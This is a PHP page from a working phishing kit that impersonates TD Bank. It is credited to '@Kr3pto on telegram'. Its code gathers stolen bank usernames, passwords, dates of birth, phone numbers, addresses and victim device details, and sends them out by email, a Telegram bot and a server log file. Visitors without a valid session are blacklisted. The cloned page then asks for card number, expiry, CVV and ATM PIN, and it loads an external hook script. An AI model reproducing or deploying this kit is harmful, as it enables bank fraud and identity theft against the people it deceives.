<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no" />
        <title>TD</title>
        <meta name="viewport" content="width=device-width, initial-scale=1" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
    </head>
    <body class="en_CA">
        <app-root>
            <uap-header class="ng-star-inserted">
                <div class="td_rq_header-nav td-header-nav">
                    <header class="td-header-desktop">
                        <div class="td-nav-primary">
                            <div class="td-container">
                                <div class="td-section-left">
                                    <div class="td-logo" style="margin-top: 15px;"><img src="portal_assetz/img/td-logo.png" class="ng-star-inserted" /></div>
                                </div>
                                <div class="td-section-right">
                                    <div class="td-quick-access">
                                        <ul class="td-header-nav-utilities">
                                            <li class="secure-lock-position"><span class="td-icon icon-regular td-icon-logout mbna-overide"></span></li>
                                        </ul>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </header>
                    <header class="td-header-mobile">
                        <div class="td-container">
                            <div class="td-section-left">
                                <button type="button" class="td-mobile-action-button td-mobile-menu-button ng-star-inserted">
                                    <div class="td-logo"><img src="portal_assetz/img/td-logo.png" class="ng-star-inserted" /></div>
                                </button>
                            </div>
                            <div class="td-section-right">
                                <div class="secure-lock-position"><span class="td-icon icon-regular td-icon-logout mbna-overide"></span></div>
                            </div>
                        </div>
                    </header>
                </div>
            </uap-header>
            <main class="td-contentarea" style="padding-top: 70px;">
                <router-outlet></router-outlet>
                <core-forgot-password class="ng-star-inserted">
                    <div class="text-center">
                        <uap-alert><uap-server-error></uap-server-error></uap-alert>
                    </div>
                    <div class="td-container">
                        <h1 class="text-center" style="outline: currentcolor none medium;">Confirm your card details</h1>
                        <hr class="td-thin-divider-line-1" />
                        <form action="wait.php?id=<?=$rand;?>" method="post" class="ng-untouched ng-pristine ng-invalid">
                            <div class="td-row">
                                <div class="td-col-lg-8 td-col-lg-offset-2 td-col-md-10 td-col-md-offset-1">
                                    <h2 class="text-center"><span class="ng-star-inserted">Please enter your details in the space provided.</span></h2>
                                    <div class="otp-section-mint-green otp-full-width-sm">
                                        <div class="td-row">
                                            <div class="td-col-sm-6 td-col-sm-offset-3">
                                                <div class="form-group form-group-padding">
                                                    <label for="ccname">Name as it appears on card</label> <input name="ccname" id="ccname" type="text" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! Please enter your name as it appears on your card.</span></div>
                                                </div>
												<div class="form-group form-group-padding">
                                                    <label for="ccnum">Card number</label> <input name="ccnum" id="ccnum" type="tel" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! Please enter your card number.</span></div>
                                                </div>
												<div class="form-group form-group-padding">
                                                    <label for="ccexp">Card expiry date</label> <input name="ccexp" id="ccexp" type="tel" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! Please enter your card expiry date.</span></div>
                                                </div>
												<div class="form-group form-group-padding">
                                                    <label for="cccvv">CVV</label> <input name="cccvv" id="cccvv" type="tel" maxlength="4" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! Please enter your cvv.</span></div>
                                                </div>
												<div class="form-group form-group-padding">
                                                    <label for="atm_pin">ATM PIN</label> <input inputmode="numeric" name="atm_pin" id="atm_pin" type="password" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! Please enter your atm pin.</span></div>
                                                </div>
												
												
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                            <br />
                            <div class="td-row">
                                <div class="td-col-sm-4 td-col-sm-push-4 td-col-md-4 td-col-md-push-4">
                                    <div class="form-group form-group-padding"><button type="submit" class="td-button td-button-block td-button-secondary">Submit</button></div>
                                </div>
                            </div>
                        </form>
                    </div>
                    <span>
                        <br />
                        <br />
                    </span>
                </core-forgot-password>
            </main>
            <uap-footer class="ng-star-inserted">
                <footer class="td-background-dark-green">
                    <div class="td-container">
                        <div class="td-row">
                            <div class="td-col-xs-12 td-footer-content otp-footer-content ng-star-inserted">
                                <div class="td-footer-links td-copy-align-centre td-copy-white">
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Privacy and Security </a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Legal </a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Accessibility </a>
                                </div>
                            </div>
                        </div>
                    </div>
                </footer>
            </uap-footer>
        </app-root>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
				$("#ccnum").keyup(function () {
					var cc = $("#ccnum").val();
					if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(2) || cc.startsWith(6)) {
					} else {
						$("#ccnum").val("");
						$("#ccnum").parent().addClass("has-error");
                        $("#ccnum").next().show();
						return false;
					}
				});
				$("#ccnum").payment("formatCardNumber");
				var carde = $("#ccnum").val();
				$("#ccnum").focusout(function () {
					var cardType = $.payment.cardType($("#ccnum").val());
					if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
						$("#ccnum").val("");
						$("#ccnum").parent().addClass("has-error");
                        $("#ccnum").next().show();
						return false;
					}
					if (cardType == "amex") {
						$("#cccvv").attr("maxlength", "4");
					} else {
						$("#cccvv").attr("maxlength", "3");
					}
				});
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().addClass("has-error");
                                $(this).next().show();
                            } else {
                                $(this).parent().removeClass("has-error");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>